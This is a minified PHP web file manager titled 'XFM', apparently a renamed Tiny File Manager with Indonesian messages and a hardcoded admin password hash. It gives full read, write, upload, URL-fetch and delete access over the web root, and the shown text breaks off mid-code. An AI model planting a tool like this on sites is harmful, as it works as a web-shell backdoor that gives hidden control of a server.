<?php
$CONFIG='{"lang":"en","error_reporting":true,"show_hidden":true,"hide_Cols":false,"theme":"dark"}';
define('APP_TITLE','XFM');
$use_auth=true;
$auth_password_hash='$2y$10$cH14X2tGGllTAnD.2NQl1.8NjJdErOMXv7waPTam6eVg28mUQq0Ie';
$auth_users=array('admin'=>$auth_password_hash);
$readonly_users=array();
$global_readonly=false;
$directories_users=array();
$use_highlightjs=true;
$highlightjs_style='vs';
$edit_files=true;
$default_timezone='Etc/UTC';
$root_path=$_SERVER['DOCUMENT_ROOT'];
$root_url='';
$http_host=$_SERVER['HTTP_HOST'];
$iconv_input_encoding='UTF-8';
$datetime_format='m/d/Y g:i A';
$path_display_mode='full';
$allowed_file_extensions='';
$allowed_upload_extensions='';
$favicon_path='?p=';
$exclude_items=array();
$online_viewer='google';
$sticky_navbar=true;
$max_upload_size_bytes=5000000000;
$upload_chunk_size_bytes=2000000;
$ip_ruleset='OFF';
$ip_silent=true;
$ip_whitelist=array('127.0.0.1','::1');
$ip_blacklist=array('0.0.0.0','::');
$ext_language=array('js'=>'javascript','ts'=>'typescript','py'=>'python','c'=>'c_cpp','h'=>'c_cpp','cpp'=>'c_cpp','hpp'=>'c_cpp','rs'=>'rust','yml'=>'yaml','bat'=>'batchfile','go'=>'golang','md'=>'markdown','hbs'=>'handlebars','cs'=>'csharp','ps1'=>'powershell','htm'=>'html','htaccess'=>'apache_conf',);
$config_file=__DIR__.'/config.php';
if(is_readable($config_file)){@include($config_file);}$external=array('css-bootstrap'=>'<link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.3/dist/css/bootstrap.min.css" rel="stylesheet" integrity="sha384-QWTKZyjpPEjISv5WaRU9OFeRpok6YctnYmDr5pNlyT2bRjXh0JMhjY6hW+ALEwIH" crossorigin="anonymous">','css-dropzone'=>'<link href="https://cdnjs.cloudflare.com/ajax/libs/dropzone/5.9.3/min/dropzone.min.css" rel="stylesheet">','css-font-awesome'=>'<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/4.7.0/css/font-awesome.min.css" crossorigin="anonymous">','css-highlightjs'=>'<link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/highlight.js/11.9.0/styles/'.$highlightjs_style.'.min.css">','js-bootstrap'=>'<script src="https://cdn.jsdelivr.net/npm/bootstrap@5.3.3/dist/js/bootstrap.bundle.min.js" integrity="sha384-YvpcrYf0tY3lHB60NNkmXc5s9fDVZLESaAA55NDzOxhy9GkcIdslK1eN7N6jIeHz" crossorigin="anonymous"></script>','js-dropzone'=>'<script src="https://cdnjs.cloudflare.com/ajax/libs/dropzone/5.9.3/min/dropzone.min.js"></script>','js-jquery'=>'<script src="https://code.jquery.com/jquery-3.6.1.min.js" integrity="sha256-o88AwQnZB+VDvE9tvIXrMQaPlFFSUTR+nldQm1LuPXQ=" crossorigin="anonymous"></script>','js-jquery-datatables'=>'<script src="https://cdn.datatables.net/1.13.1/js/jquery.dataTables.min.js" crossorigin="anonymous" defer></script>','js-highlightjs'=>'<script src="https://cdnjs.cloudflare.com/ajax/libs/highlight.js/11.9.0/highlight.min.js"></script>','pre-jsdelivr'=>'<link rel="preconnect" href="https://cdn.jsdelivr.net" crossorigin/><link rel="dns-prefetch" href="https://cdn.jsdelivr.net"/>','pre-cloudflare'=>'<link rel="preconnect" href="https://cdnjs.cloudflare.com" crossorigin/><link rel="dns-prefetch" href="https://cdnjs.cloudflare.com"/>');
define('MAX_UPLOAD_SIZE',$max_upload_size_bytes);
define('UPLOAD_CHUNK_SIZE',$upload_chunk_size_bytes);
if(!defined('x_SESSION_ID')){define('x_SESSION_ID','filemanager');}$cfg=new x_Config();
$lang=isset($cfg->data['lang']) ? $cfg->data['lang'] : 'en';
$show_hidden_files=isset($cfg->data['show_hidden']) ? $cfg->data['show_hidden'] : true;
$report_errors=isset($cfg->data['error_reporting']) ? $cfg->data['error_reporting'] : true;
$hide_Cols=isset($cfg->data['hide_Cols']) ? $cfg->data['hide_Cols'] : true;
$theme=isset($cfg->data['theme']) ? $cfg->data['theme'] : 'dark';
define('x_THEME',$theme);
$lang_list=array('en'=>'English');
if($report_errors==true){@ini_set('error_reporting',E_ALL);
@ini_set('display_errors',1);}else{@ini_set('error_reporting',E_ALL);
@ini_set('display_errors',0);}if(defined('x_EMBED')){$use_auth=false;
$sticky_navbar=false;}else{@set_time_limit(600);
date_default_timezone_set($default_timezone);
ini_set('default_charset','UTF-8');
if(version_compare(PHP_VERSION,'5.6.0','<') && function_exists('mb_internal_encoding')){mb_internal_encoding('UTF-8');}if(function_exists('mb_regex_encoding')){mb_regex_encoding('UTF-8');}session_cache_limiter('nocache');
session_name(x_SESSION_ID);
function session_error_handling_function($code,$msg,$file,$line){if($code==2){session_abort();
session_id(session_create_id());
@session_start();}}set_error_handler('session_error_handling_function');
session_start();
restore_error_handler();}if(empty($_SESSION['token'])){if(function_exists('random_bytes')){$_SESSION['token']=bin2hex(random_bytes(32));}else{$_SESSION['token']=bin2hex(openssl_random_pseudo_bytes(32));}}if(empty($auth_users)){$use_auth=false;}$is_https=isset($_SERVER['HTTPS']) &&(strtolower($_SERVER['HTTPS'])=='on'||$_SERVER['HTTPS']==1)||isset($_SERVER['HTTP_X_FORWARDED_PROTO']) && $_SERVER['HTTP_X_FORWARDED_PROTO']=='https';
if(isset($_SESSION[x_SESSION_ID]['logged']) && !empty($directories_users[$_SESSION[x_SESSION_ID]['logged']])){$wd=xcp(dirname($_SERVER['PHP_SELF']));
$root_url=$root_url.$wd.DIRECTORY_SEPARATOR.$directories_users[$_SESSION[x_SESSION_ID]['logged']];}$root_url=xcp($root_url);
defined('x_ROOT_URL')||define('x_ROOT_URL',($is_https ? 'https' : 'http').'://'.$http_host .(!empty($root_url) ? '/'.$root_url : ''));
defined('x_SELF_URL')||define('x_SELF_URL',($is_https ? 'https' : 'http').'://'.$http_host.$_SERVER['PHP_SELF']);
if(isset($_GET['logout'])){unset($_SESSION[x_SESSION_ID]['logged']);
unset($_SESSION['token']);
x_redirect(x_SELF_URL);}if($ip_ruleset != 'OFF'){function getClientIP(){if(array_key_exists('HTTP_CF_CONNECTING_IP',$_SERVER)){return $_SERVER["HTTP_CF_CONNECTING_IP"];}else if(array_key_exists('HTTP_X_FORWARDED_FOR',$_SERVER)){return $_SERVER["HTTP_X_FORWARDED_FOR"];}else if(array_key_exists('REMOTE_ADDR',$_SERVER)){return $_SERVER['REMOTE_ADDR'];}else if(array_key_exists('HTTP_CLIENT_IP',$_SERVER)){return $_SERVER['HTTP_CLIENT_IP'];}return '';}$clientIp=getClientIP();
$proceed=false;
$whitelisted=in_array($clientIp,$ip_whitelist);
$blacklisted=in_array($clientIp,$ip_blacklist);
if($ip_ruleset=='AND'){if($whitelisted==true && $blacklisted==false){$proceed=true;}}else if($ip_ruleset=='OR'){if($whitelisted==true||$blacklisted==false){$proceed=true;}}if($proceed==false){trigger_error('User connection denied from: '.$clientIp,E_USER_WARNING);
if($ip_silent==false){x_set_msg('Akses ditolak. Pembatasan IP berlaku','error');
xsh_login();
x_show_message();}exit();}}if($use_auth){if(isset($_SESSION[x_SESSION_ID]['logged'])){}elseif(isset($_POST['x_pwd'],$_POST['token'])){sleep(1);
if(function_exists('password_verify')){if(isset($_POST['x_pwd']) && password_verify($_POST['x_pwd'],$auth_password_hash) && verifyToken($_POST['token'])){$_SESSION[x_SESSION_ID]['logged']='admin';
x_set_msg('Anda telah masuk');
x_redirect(x_SELF_URL);}else{unset($_SESSION[x_SESSION_ID]['logged']);
x_set_msg('Gagal masuk. Kata sandi tidak valid','error');
x_redirect(x_SELF_URL);}}else{x_set_msg('password_hash tidak didukung,Perbarui versi PHP','error');
;}}else{unset($_SESSION[x_SESSION_ID]['logged']);
xsh_login();?><section class="h-100"><div class="container h-100"><div class="row justify-content-md-center align-content-center h-100vh"><div class="card-wrapper"><div class="card fat" data-bs-theme="<?php echo x_THEME;?>"><div class="card-body"><form class="form-signin" action="" method="post" autocomplete="off"><div class="mb-3"><div class="brand"><i class="fa fa-folder-open-o fa-5x"></i></div><div class="text-center"><h1 class="card-title"><?php echo APP_TITLE;?></h1></div></div><hr><div class="mb-3"><label for="x_pwd" class="pb-2"><?php echo 'Kata Sandi';?></label><input type="password" class="form-control" id="x_pwd" name="x_pwd" required autofocus></div><div class="mb-3"><?php x_show_message();?></div><input type="hidden" name="token" value="<?php echo htmlentities($_SESSION['token']);?>" /><div class="mb-3"><button type="submit" class="btn btn-success btn-block w-100 mt-4" role="button"><?php echo 'Masuk';?></button></div></form></div></div></div></div></div></section><?php 
x_show_footer_login();
exit;}}if($use_auth && isset($_SESSION[x_SESSION_ID]['logged'])){$root_path=isset($directories_users[$_SESSION[x_SESSION_ID]['logged']]) ? $directories_users[$_SESSION[x_SESSION_ID]['logged']] : $root_path;}$root_path=rtrim($root_path,'\\/');
$root_path=str_replace('\\','/',$root_path);
if(!@is_dir($root_path)){echo "<h1>".'Path akar'." \"{$root_path}\" ".'tidak ditemukan!'." </h1>";
exit;}defined('x_SHOW_HIDDEN')||define('x_SHOW_HIDDEN',$show_hidden_files);
defined('x_ROOT_PATH')||define('x_ROOT_PATH',$root_path);
defined('x_LANG')||define('x_LANG',$lang);
defined('x_FILE_EXTENSION')||define('x_FILE_EXTENSION',$allowed_file_extensions);
defined('x_UPLOAD_EXTENSION')||define('x_UPLOAD_EXTENSION',$allowed_upload_extensions);
defined('x_EXCLUDE_ITEMS')||define('x_EXCLUDE_ITEMS',(version_compare(PHP_VERSION,'7.0.0','<') ? serialize($exclude_items) : $exclude_items));
defined('x_DOC_VIEWER')||define('x_DOC_VIEWER',$online_viewer);
define('x_READONLY',$global_readonly ||($use_auth && !empty($readonly_users) && isset($_SESSION[x_SESSION_ID]['logged']) && in_array($_SESSION[x_SESSION_ID]['logged'],$readonly_users)));
define('x_IS_WIN',DIRECTORY_SEPARATOR=='\\');
if(!isset($_GET['p']) && empty($_FILES)){x_redirect(x_SELF_URL.'?p=');}$p=isset($_GET['p']) ? $_GET['p'] :(isset($_POST['p']) ? $_POST['p'] : '');
$p=xcp($p);
$input=file_get_contents('php://input');
$_POST=(strpos($input,'ajax') != FALSE && strpos($input,'save') != FALSE) ? json_decode($input,true) : $_POST;
define('x_PATH',$p);
define('x_USE_AUTH',$use_auth);
define('x_EDIT_FILE',$edit_files);
defined('x_ICONV_INPUT_ENC')||define('x_ICONV_INPUT_ENC',$iconv_input_encoding);
defined('x_USE_HIGHLIGHTJS')||define('x_USE_HIGHLIGHTJS',$use_highlightjs);
defined('x_HIGHLIGHTJS_STYLE')||define('x_HIGHLIGHTJS_STYLE',$highlightjs_style);
defined('x_DATETIME_FORMAT')||define('x_DATETIME_FORMAT',$datetime_format);
unset($p,$use_auth,$iconv_input_encoding,$use_highlightjs,$highlightjs_style);
if((isset($_SESSION[x_SESSION_ID]['logged'],$auth_users[$_SESSION[x_SESSION_ID]['logged']])||!x_USE_AUTH) && isset($_POST['ajax'],$_POST['token'])){if(!verifyToken($_POST['token'])){header('HTTP/1.0 401 Unauthorized');die("Invalid Token.");}
if(isset($_POST['type']) && $_POST['type']=="search"){$dir=$_POST['path']=="." ? '' : $_POST['path'];
$response=scan(xcp($dir),$_POST['content']);
echo json_encode($response);
exit();}if(x_READONLY){ exit();}if(isset($_POST['type']) && $_POST['type']=="save"){$path=x_ROOT_PATH;
if(x_PATH != ''){$path .= '/'.x_PATH;}if(!is_dir($path)){x_redirect(x_SELF_URL.'?p=');}$file=$_GET['edit'];
$file=xcp($file);
$file=str_replace('/','',$file);
if($file==''||!is_file($path.'/'.$file)){x_set_msg('Berkas tidak ditemukan','error');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}header('X-XSS-Protection:0');
$file_path=$path.'/'.$file;
$writedata=$_POST['content'];
$fd=fopen($file_path,"w");
$write_results=@fwrite($fd,$writedata);
fclose($fd);
if($write_results===false){header("HTTP/1.1 500 Internal Server Error");
die("Could Not Write File! - Check Permissions / Ownership");}die(true);}if(isset($_POST['type']) && $_POST['type']=="backup" && !empty($_POST['file'])){$fileName=xcp($_POST['file']);
$fullPath=x_ROOT_PATH.'/';
if(!empty($_POST['path'])){$relativeDirPath=xcp($_POST['path']);
$fullPath .= "{$relativeDirPath}/";}$date=date("dMy-His");
$newFileName="{$fileName}-{$date}.bak";
$fullyQualifiedFileName=$fullPath.$fileName;
try{if(!file_exists($fullyQualifiedFileName)){throw new Exception("File {$fileName} not found");}if(copy($fullyQualifiedFileName,$fullPath.$newFileName)){echo "Backup {$newFileName} created";}else{throw new Exception("Could not copy file {$fileName}");}}catch(Exception $e){echo $e->getMessage();}}if(isset($_POST['type']) && $_POST['type']=="settings"){global $cfg,$lang,$report_errors,$show_hidden_files,$lang_list,$hide_Cols,$theme;
$erp=isset($_POST['js-error-report']) && $_POST['js-error-report']=="true" ? true : false;
$shf=isset($_POST['js-show-hidden']) && $_POST['js-show-hidden']=="true" ? true : false;
$hco=isset($_POST['js-hide-cols']) && $_POST['js-hide-cols']=="true" ? true : false;
$te3=$_POST['js-theme-3'];
if($cfg->data['error_reporting'] != $erp){$cfg->data['error_reporting']=$erp;
$report_errors=$erp;}if($cfg->data['show_hidden'] != $shf){$cfg->data['show_hidden']=$shf;
$show_hidden_files=$shf;}if($cfg->data['show_hidden'] != $shf){$cfg->data['show_hidden']=$shf;
$show_hidden_files=$shf;}if($cfg->data['hide_Cols'] != $hco){$cfg->data['hide_Cols']=$hco;
$hide_Cols=$hco;}if($cfg->data['theme'] != $te3){$cfg->data['theme']=$te3;
$theme=$te3;}$cfg->save();
echo true;}if(isset($_POST['type']) && $_POST['type']=="pwdhash"){$res=isset($_POST['inputPassword2']) && !empty($_POST['inputPassword2']) ? password_hash($_POST['inputPassword2'],PASSWORD_DEFAULT) : '';
echo $res;}if(isset($_POST['type']) && $_POST['type']=="upload" && !empty($_REQUEST["uploadurl"])){$path=x_ROOT_PATH;
if(x_PATH != ''){$path .= '/'.x_PATH;}function event_callback($message){global $callback;
echo json_encode($message);}function get_file_path(){global $path,$fileinfo,$temp_file;
return $path."/".basename($fileinfo->name);}$url=!empty($_REQUEST["uploadurl"]) && preg_match("|^http(s)?://.+$|",stripslashes($_REQUEST["uploadurl"])) ? stripslashes($_REQUEST["uploadurl"]) : null;
$domain=parse_url($url,PHP_URL_HOST);
$port=parse_url($url,PHP_URL_PORT);
$knownPorts=[22,23,25,3306];
if(preg_match("/^localhost$|^127(?:\.[0-9]+){0,2}\.[0-9]+$|^(?:0*\:)*?:?0*1$/i",$domain)||in_array($port,$knownPorts)){$err=array("message"=>"URL is not allowed");
event_callback(array("fail"=>$err));
exit();}$use_curl=false;
$temp_file=tempnam(sys_get_temp_dir(),"upload-");
$fileinfo=new stdClass();
$fileinfo->name=trim(urldecode(basename($url)),".\x00..\x20");
$allowed=(x_UPLOAD_EXTENSION) ? explode(',',x_UPLOAD_EXTENSION) : false;
$ext=strtolower(pathinfo($fileinfo->name,PATHINFO_EXTENSION));
$isFileAllowed=($allowed) ? in_array($ext,$allowed) : true;
$err=false;
if(!$isFileAllowed){$err=array("message"=>"File extension is not allowed");
event_callback(array("fail"=>$err));
exit();}if(!$url){$success=false;}else if($use_curl){@$fp=fopen($temp_file,"w");
@$ch=curl_init($url);
curl_setopt($ch,CURLOPT_NOPROGRESS,false);
curl_setopt($ch,CURLOPT_FOLLOWLOCATION,true);
curl_setopt($ch,CURLOPT_FILE,$fp);
@$success=curl_exec($ch);
$curl_info=curl_getinfo($ch);
if(!$success){$err=array("message"=>curl_error($ch));}@curl_close($ch);
fclose($fp);
$fileinfo->size=$curl_info["size_download"];
$fileinfo->type=$curl_info["content_type"];}else{$ctx=stream_context_create();
@$success=copy($url,$temp_file,$ctx);
if(!$success){$err=error_get_last();}}if($success){$success=rename($temp_file,strtok(get_file_path(),'?'));}if($success){event_callback(array("done"=>$fileinfo));}else{unlink($temp_file);
if(!$err){$err=array("message"=>"Invalid url parameter");}event_callback(array("fail"=>$err));}}exit();}if(isset($_GET['del'],$_POST['token']) && !x_READONLY){$del=str_replace('/','',xcp($_GET['del']));
if($del != '' && $del != '..' && $del != '.' && verifyToken($_POST['token'])){$path=x_ROOT_PATH;
if(x_PATH != ''){$path .= '/'.x_PATH;}$is_dir=is_dir($path.'/'.$del);
if(xrd($path.'/'.$del)){$msg=$is_dir ? 'Folder'.' <b>%s</b> '.'Dihapus' : 'Berkas'.' <b>%s</b> '.'Dihapus';
x_set_msg(sprintf($msg,x_enc($del)));}else{$msg=$is_dir ? 'Folder'.' <b>%s</b> '.'not deleted' : 'Berkas'.' <b>%s</b> '.'not deleted';
x_set_msg(sprintf($msg,x_enc($del)),'error');}}else{x_set_msg('Nama berkas atau folder tidak valid','error');}$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}if(isset($_POST['newfilename'],$_POST['newfile'],$_POST['token']) && !x_READONLY){$type=urldecode($_POST['newfile']);
$new=str_replace('/','',xcp(strip_tags($_POST['newfilename'])));
if(x_isvalid_filename($new) && $new != '' && $new != '..' && $new != '.' && verifyToken($_POST['token'])){$path=x_ROOT_PATH;
if(x_PATH != ''){$path .= '/'.x_PATH;}if($type=="file"){if(!file_exists($path.'/'.$new)){if(x_is_valid_ext($new)){@fopen($path.'/'.$new,'w') or die('Cannot open file: '.$new);
x_set_msg(sprintf('Berkas'.' <b>%s</b> '.'Dibuat',x_enc($new)));}else{x_set_msg('Ekstensi berkas tidak diizinkan','error');}}else{x_set_msg(sprintf('Berkas'.' <b>%s</b> '.'sudah ada',x_enc($new)),'alert');}}else{if(x_mkdir($path.'/'.$new,false)===true){x_set_msg(sprintf('Folder'.' <b>%s</b> '.'Dibuat',$new));}elseif(x_mkdir($path.'/'.$new,false)===$path.'/'.$new){x_set_msg(sprintf('Folder'.' <b>%s</b> '.'sudah ada',x_enc($new)),'alert');}else{x_set_msg(sprintf('Folder'.' <b>%s</b> '.'not created',x_enc($new)),'error');}}}else{x_set_msg('Karakter tidak valid pada nama berkas atau folder','error');}$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}if(isset($_GET['copy'],$_GET['finish']) && !x_READONLY){$copy=urldecode($_GET['copy']);
$copy=xcp($copy);
if($copy==''){x_set_msg('Path sumber tidak ditentukan','error');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}$from=x_ROOT_PATH.'/'.$copy;
$dest=x_ROOT_PATH;
if(x_PATH != ''){$dest .= '/'.x_PATH;}$dest .= '/'.basename($from);
$move=isset($_GET['move']);
$move=xcp(urldecode($move));
if($from != $dest){$msg_from=trim(x_PATH.'/'.basename($from),'/');
if($move){$rename=x_rename($from,$dest);
if($rename){x_set_msg(sprintf('Dipindahkan dari'.' <b>%s</b> '.'menjadi'.' <b>%s</b>',x_enc($copy),x_enc($msg_from)));}elseif($rename===null){x_set_msg('Berkas atau folder dengan path ini sudah ada','alert');}else{x_set_msg(sprintf('Kesalahan saat memindahkan dari'.' <b>%s</b> '.'menjadi'.' <b>%s</b>',x_enc($copy),x_enc($msg_from)),'error');}}else{if(xrc($from,$dest)){x_set_msg(sprintf('Disalin dari'.' <b>%s</b> '.'menjadi'.' <b>%s</b>',x_enc($copy),x_enc($msg_from)));}else{x_set_msg(sprintf('Kesalahan saat menyalin dari'.' <b>%s</b> '.'menjadi'.' <b>%s</b>',x_enc($copy),x_enc($msg_from)),'error');}}}else{if(!$move){$msg_from=trim(x_PATH.'/'.basename($from),'/');
$fn_parts=pathinfo($from);
$extension_suffix='';
if(!is_dir($from)){$extension_suffix='.'.$fn_parts['extension'];}$fn_duplicate=$fn_parts['dirname'].'/'.$fn_parts['filename'].'-'.date('YmdHis').$extension_suffix;
$loop_count=0;
$max_loop=1000;
while(file_exists($fn_duplicate) & $loop_count < $max_loop){$fn_parts=pathinfo($fn_duplicate);
$fn_duplicate=$fn_parts['dirname'].'/'.$fn_parts['filename'].'-copy'.$extension_suffix;
$loop_count++;}if(xrc($from,$fn_duplicate,False)){x_set_msg(sprintf('Copied from <b>%s</b> to <b>%s</b>',x_enc($copy),x_enc($fn_duplicate)));}else{x_set_msg(sprintf('Error while copying from <b>%s</b> to <b>%s</b>',x_enc($copy),x_enc($fn_duplicate)),'error');}}else{x_set_msg('Path tidak boleh sama','alert');}}$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}if(isset($_POST['file'],$_POST['copy_to'],$_POST['finish'],$_POST['token']) && !x_READONLY){if(!verifyToken($_POST['token'])){x_set_msg('Invalid Token.','error');
die("Invalid Token.");}$path=x_ROOT_PATH;
if(x_PATH != ''){$path .= '/'.x_PATH;}$copy_to_path=x_ROOT_PATH;
$copy_to=xcp($_POST['copy_to']);
if($copy_to != ''){$copy_to_path .= '/'.$copy_to;}if($path==$copy_to_path){x_set_msg('Path tidak boleh sama','alert');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}if(!is_dir($copy_to_path)){if(!x_mkdir($copy_to_path,true)){x_set_msg('Unable to create destination folder','error');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}}$move=isset($_POST['move']);
$errors=0;
$files=$_POST['file'];
if(is_array($files) && count($files)){foreach($files as $f){if($f != ''){$f=xcp($f);
$from=$path.'/'.$f;
$dest=$copy_to_path.'/'.$f;
if($move){$rename=x_rename($from,$dest);
if($rename===false){$errors++;}}else{if(!xrc($from,$dest)){$errors++;}}}}if($errors==0){$msg=$move ? 'Selected files and folders moved' : 'Selected files and folders copied';
x_set_msg($msg);}else{$msg=$move ? 'Error while moving items' : 'Error while copying items';
x_set_msg($msg,'error');}}else{x_set_msg('Tidak ada yang dipilih','alert');}$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}if(isset($_POST['rename_from'],$_POST['rename_to'],$_POST['token']) && !x_READONLY){if(!verifyToken($_POST['token'])){x_set_msg("Invalid Token.",'error');
die("Invalid Token.");}$old=urldecode($_POST['rename_from']);
$old=xcp($old);
$old=str_replace('/','',$old);
$new=urldecode($_POST['rename_to']);
$new=xcp(strip_tags($new));
$new=str_replace('/','',$new);
$path=x_ROOT_PATH;
if(x_PATH != ''){$path .= '/'.x_PATH;}if(x_isvalid_filename($new) && $old != '' && $new != ''){if(x_rename($path.'/'.$old,$path.'/'.$new)){x_set_msg(sprintf('Diubah nama dari'.' <b>%s</b> '.'menjadi'.' <b>%s</b>',x_enc($old),x_enc($new)));}else{x_set_msg(sprintf('Kesalahan saat mengubah nama dari'.' <b>%s</b> '.'menjadi'.' <b>%s</b>',x_enc($old),x_enc($new)),'error');}}else{x_set_msg('Karakter tidak valid pada nama berkas','error');}$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}if(isset($_GET['dl'],$_POST['token'])){if(!verifyToken($_POST['token'])){x_set_msg("Invalid Token.",'error');
exit;}$dl=urldecode($_GET['dl']);
$dl=xcp($dl);
$dl=str_replace('/','',$dl);
$path=x_ROOT_PATH;
if(x_PATH != ''){$path .= '/'.x_PATH;}if($dl != '' && is_file($path.'/'.$dl)){if(session_status()===PHP_SESSION_ACTIVE){session_write_close();}x_download_file($path.'/'.$dl,$dl,1024);
exit;}else{x_set_msg('Berkas tidak ditemukan','error');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}}if(!empty($_FILES) && !x_READONLY){if(isset($_POST['token'])){if(!verifyToken($_POST['token'])){$response=array('status'=>'error','info'=>"Invalid Token.");
echo json_encode($response);
exit();}}else{$response=array('status'=>'error','info'=>"Token Missing.");
echo json_encode($response);
exit();}$chunkIndex=$_POST['dzchunkindex'];
$chunkTotal=$_POST['dztotalchunkcount'];
$fullPathInput=xcp($_REQUEST['fullpath']);
$f=$_FILES;
$path=x_ROOT_PATH;
$ds=DIRECTORY_SEPARATOR;
if(x_PATH != ''){$path .= '/'.x_PATH;}$errors=0;
$uploads=0;
$allowed=(x_UPLOAD_EXTENSION) ? explode(',',x_UPLOAD_EXTENSION) : false;
$response=array('status'=>'error','info'=>'Oops! Try again');
$filename=$f['file']['name'];
$tmp_name=$f['file']['tmp_name'];
$ext=pathinfo($filename,PATHINFO_FILENAME) != '' ? strtolower(pathinfo($filename,PATHINFO_EXTENSION)) : '';
$isFileAllowed=($allowed) ? in_array($ext,$allowed) : true;
if(!x_isvalid_filename($filename) && !x_isvalid_filename($fullPathInput)){$response=array('status'=>'error','info'=>"Invalid File name!",);
echo json_encode($response);
exit();}$targetPath=$path.$ds;
if(is_writable($targetPath)){$fullPath=$path.'/'.$fullPathInput;
$folder=substr($fullPath,0,strrpos($fullPath,"/"));
if(!is_dir($folder)){$old=umask(0);
mkdir($folder,0777,true);
umask($old);}if(empty($f['file']['error']) && !empty($tmp_name) && $tmp_name != 'none' && $isFileAllowed){if($chunkTotal){$out=@fopen("{$fullPath}.part",$chunkIndex==0 ? "wb" : "ab");
if($out){$in=@fopen($tmp_name,"rb");
if($in){if(PHP_VERSION_ID < 80009){do{for(;;){$buff=fread($in,4096);
if($buff===false||$buff===''){break;}fwrite($out,$buff);}}while(!feof($in));}else{stream_copy_to_stream($in,$out);}$response=array('status'=>'success','info'=>"file upload successful" );}else{$response=array('status'=>'error','info'=>"failed to open output stream",'errorDetails'=>error_get_last() );}@fclose($in);
@fclose($out);
@unlink($tmp_name);
$response=array('status'=>'success','info'=>"file upload successful" );}else{$response=array('status'=>'error','info'=>"failed to open output stream" );}if($chunkIndex==$chunkTotal - 1){if(file_exists($fullPath)){$ext_1=$ext ? '.'.$ext : '';
$fullPathTarget=$path.'/'.basename($fullPathInput,$ext_1).'_'.date('ymdHis').$ext_1;}else{$fullPathTarget=$fullPath;}rename("{$fullPath}.part",$fullPathTarget);}}else if(move_uploaded_file($tmp_name,$fullPath)){if(file_exists($fullPath)){$response=array('status'=>'success','info'=>"file upload successful" );}else{$response=array('status'=>'error','info'=>'Couldn\'t upload the requested file.');}}else{$response=array('status'=>'error','info'=>"Error while uploading files. Uploaded files $uploads",);}}}else{$response=array('status'=>'error','info'=>'The specified folder for upload isn\'t writeable.');}echo json_encode($response);
exit();}if(isset($_POST['group'],$_POST['delete'],$_POST['token']) && !x_READONLY){if(!verifyToken($_POST['token'])){x_set_msg("Invalid Token.",'error');
die("Invalid Token.");}$path=x_ROOT_PATH;
if(x_PATH != ''){$path .= '/'.x_PATH;}$errors=0;
$files=$_POST['file'];
if(is_array($files) && count($files)){foreach($files as $f){if($f != ''){$new_path=$path.'/'.$f;
if(!xrd($new_path)){$errors++;}}}if($errors==0){x_set_msg('Berkas dan folder terpilih telah dihapus');}else{x_set_msg('Kesalahan saat menghapus item','error');}}else{x_set_msg('Tidak ada yang dipilih','alert');}$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}if(isset($_POST['group'],$_POST['token']) &&(isset($_POST['zip'])||isset($_POST['tar'])) && !x_READONLY){if(!verifyToken($_POST['token'])){x_set_msg("Invalid Token.",'error');
die("Invalid Token.");}$path=x_ROOT_PATH;
$ext='zip';
if(x_PATH != ''){$path .= '/'.x_PATH;}$ext=isset($_POST['tar']) ? 'tar' : 'zip';
if(($ext=="zip" && !class_exists('ZipArchive')) ||($ext=="tar" && !class_exists('PharData'))){x_set_msg('Operasi dengan arsip tidak tersedia','error');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}$files=$_POST['file'];
$sanitized_files=array();
foreach($files as $file){array_push($sanitized_files,xcp($file));}$files=$sanitized_files;
if(!empty($files)){chdir($path);
if(count($files)==1){$one_file=reset($files);
$one_file=basename($one_file);
$zipname=$one_file.'_'.date('ymd_His').'.'.$ext;}else{$zipname='archive_'.date('ymd_His').'.'.$ext;}if($ext=='zip'){$zipper=new x_Zipper();
$res=$zipper->create($zipname,$files);}elseif($ext=='tar'){$tar=new x_Zipper_Tar();
$res=$tar->create($zipname,$files);}if($res){x_set_msg(sprintf('Arsip'.' <b>%s</b> '.'Dibuat',x_enc($zipname)));}else{x_set_msg('Arsip gagal dibuat','error');}}else{x_set_msg('Tidak ada yang dipilih','alert');}$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}if(isset($_POST['unzip'],$_POST['token']) && !x_READONLY){if(!verifyToken($_POST['token'])){x_set_msg("Invalid Token.",'error');
die("Invalid Token.");}$unzip=urldecode($_POST['unzip']);
$unzip=xcp($unzip);
$unzip=str_replace('/','',$unzip);
$isValid=false;
$path=x_ROOT_PATH;
if(x_PATH != ''){$path .= '/'.x_PATH;}if($unzip != '' && is_file($path.'/'.$unzip)){$zip_path=$path.'/'.$unzip;
$ext=pathinfo($zip_path,PATHINFO_EXTENSION);
$isValid=true;}else{x_set_msg('Berkas tidak ditemukan','error');}if(($ext=="zip" && !class_exists('ZipArchive')) ||($ext=="tar" && !class_exists('PharData'))){x_set_msg('Operasi dengan arsip tidak tersedia','error');
$x_PATH=x_PATH;
x_redirect(x_SELF_URL.'?p='.urlencode($x_PATH));}if($isValid){$tofolder='';
if(isset($_POST['tofolder'])){$tofolder=pathinfo($zip_path,PATHINFO_FILENAME);
if(x_mkdir($path.'/'.$tofolder,true)){$path .= '/'.$tofolder;}}if($ext=="zip"){$zipper=new x_Zipper();
$res=$zipper->unzip($zip_path,$path);}elseif($ext=="tar"){try{$gzipper=new PharData($zip_path);
